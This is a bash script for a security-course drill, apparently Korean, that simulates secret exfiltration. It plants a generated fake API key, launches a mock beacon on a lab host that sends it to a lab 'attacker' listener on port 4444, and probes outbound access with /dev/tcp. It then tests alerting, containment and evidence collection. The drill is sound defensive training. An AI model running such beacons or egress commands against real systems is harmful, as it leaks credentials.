#!/usr/bin/env bash
# S4 보안 사고: "비정상 외부 통신과 시크릿 유출이 의심된다"
#
# 모의 상황 (안전 규칙 준수: 가짜 시크릿, 본인 환경 안의 수신 서버만 사용)
#   - 개발자가 PG(결제대행) 가맹점 비밀 키(가짜)를 담은 파일을 저장소에 커밋했고, 같은 키가 app-2 에 배포됐다.
#   - app-2 의 감염된 의존성(모의 beacon)이 그 키를 '공격자 서버'(= mon:4444, 수신 기록만 함)로 5초마다 보낸다.
#   - 동시에 외부 비표준 포트(github.com:22, 연결 가능 여부만 확인)로 나갈 수 있는지 점검한다.
#
#   사용법: scenarios/s4-secret-egress/run.sh before   # strict_egress = false
#           scenarios/s4-secret-egress/run.sh after    # strict_egress = true 로 apply 한 뒤
#   before 모드: 경보를 확인하면 Enter → 격리(유닛 중지, 해당 목적지 차단) 와 증거 수집을 한다.
set -Eeuo pipefail
. "$(dirname "$0")/../lib/common.sh"
MODE="${1:?before|after}"
HERE="$REPO/scenarios/s4-secret-egress"
WATCH="${WATCH:-180}"   # after 모드에서 관찰할 시간(초)
new_run "$HERE" "$MODE"
TARGET=app-2

FAKE_KEY="yoe_live_SIMULATED_$(head -c 12 /dev/urandom | od -An -tx1 | tr -d ' \n')"
printf 'YOE_PG_API_KEY=%s\n# SIMULATED SECRET FOR INFRA COURSE S4 - NOT A REAL CREDENTIAL\n' "$FAKE_KEY" > "$RUN_DIR/leaked.env"
echo "${FAKE_KEY:0:18}************ (masked)" > "$RUN_DIR/fake-key-masked.txt"
mark system precheck "mode=$MODE target=$TARGET strict_egress=$(rsh "$TARGET" "sudo grep ^STRICT_EGRESS /etc/yoe/node.env" | cut -d= -f2)"

# --- 1) 유출 경로 1: 저장소 커밋 (CI 의 gitleaks 가 잡는지) ------------------
"$HERE/leak-commit-check.sh" "$RUN_DIR" "$FAKE_KEY" || true

# --- 2) 공격자 서버(모의) 준비: mon 에서 4444 수신, 기록만 --------------------
MON_IP=$(rsh mon "sudo grep ^MON_IP /etc/yoe/node.env | cut -d= -f2")
T_IP=$(rsh "$TARGET" "sudo grep ^NODE_IP /etc/yoe/node.env | cut -d= -f2")
rsh mon "sudo mkdir -p /opt/yoe-sim && sudo tee /opt/yoe-sim/sink.py >/dev/null" < "$HERE/sim/sink.py"
rsh mon "sudo truncate -s0 /var/log/yoe/sim-sink.jsonl 2>/dev/null; sudo ufw allow in proto tcp from $T_IP to any port 4444 >/dev/null; \
  sudo systemd-run --unit=yoe-sim-sink --collect python3 /opt/yoe-sim/sink.py 4444 >/dev/null 2>&1 || true"
mark system sink_ready "mon:4444 (simulated attacker server, records size/time only)"

# --- 3) 침해 주입 ----------------------------------------------------------
rsh "$TARGET" "sudo mkdir -p /opt/yoe-sim && sudo tee /opt/yoe-sim/beacon.py >/dev/null" < "$HERE/sim/beacon.py"
rsh "$TARGET" "sudo tee /opt/yoe-sim/leaked.env >/dev/null" < "$RUN_DIR/leaked.env"
mark system inject "start beacon on $TARGET -> $MON_IP:4444 every 5s"
rsh "$TARGET" "sudo systemd-run --unit=yoe-sim-exfil --collect python3 /opt/yoe-sim/beacon.py $MON_IP 4444 /opt/yoe-sim/leaked.env >/dev/null"
ext=$(rsh "$TARGET" "timeout 6 bash -c '</dev/tcp/github.com/22' && echo open || echo blocked")
mark system external_port_check "github.com:22 from $TARGET => $ext"

# --- 4) 탐지 대기 (Prometheus 경보) --------------------------------------------
alert_firing() {
  curl -s --get "$PROM_URL/api/v1/query" --data-urlencode "query=ALERTS{alertstate=\"firing\",alertname=~\"$1\"}" \
    | grep -q '"alertname"'
}
DEADLINE=$(( $(epoch) + WATCH ))
detected=""
while [ "$(epoch)" -lt "$DEADLINE" ]; do
  if alert_firing "UnexpectedEgress"; then detected=UnexpectedEgress; break; fi
  if alert_firing "EgressBlocked"; then detected=EgressBlocked; break; fi
  sleep 2
done
mark auto "detected:${detected:-none}" "Prometheus ALERTS"

if [ "$MODE" = before ]; then
  echo
  echo ">>> 운영자 역할: Grafana 'YoE Overview' 의 S4 패널과 Alertmanager 에서 경보를 확인한 뒤 Enter."
  read -r _
  mark human ack_alert "operator acknowledged $detected"
  # 격리(Containment): 증거 먼저 남기고, 프로세스 중지, 목적지 차단
  "$HERE/collect-evidence.sh" "$RUN_DIR" "$TARGET"
  mark human evidence_collected "ss, process list, journal, ufw status"
  rsh "$TARGET" "sudo systemctl stop yoe-sim-exfil 2>/dev/null; sudo ufw insert 1 deny out to $MON_IP port 4444 proto tcp >/dev/null"
  mark human contain_done "stopped beacon unit, host egress deny $MON_IP:4444"
  echo ">>> 근절·복구: 키 폐기/재발급(모의) 과 DB 앱 계정 비밀번호 교체 절차는 README 의 대응 절차를 따른다."
else
  sleep 30   # 차단 상태에서 시도가 계속 막히는지 더 관찰
  "$HERE/collect-evidence.sh" "$RUN_DIR" "$TARGET"
  mark system evidence_collected ""
fi

# --- 5) 정리와 집계 ----------------------------------------------------------
"$HERE/cleanup.sh" >/dev/null 2>&1 || true
mark system cleanup_done "sim units removed, temporary ufw rules removed"
rsh mon "sudo cat /var/log/yoe/sim-sink.jsonl 2>/dev/null" > "$RUN_DIR/sink.jsonl" || true
collect_ops_logs "$RUN_DIR"
py scenarios/lib/summarize.py "$(rel "$RUN_DIR")"
rm -f "$RUN_DIR/leaked.env"   # 가짜 키라도 결과물에는 마스킹본만 남긴다
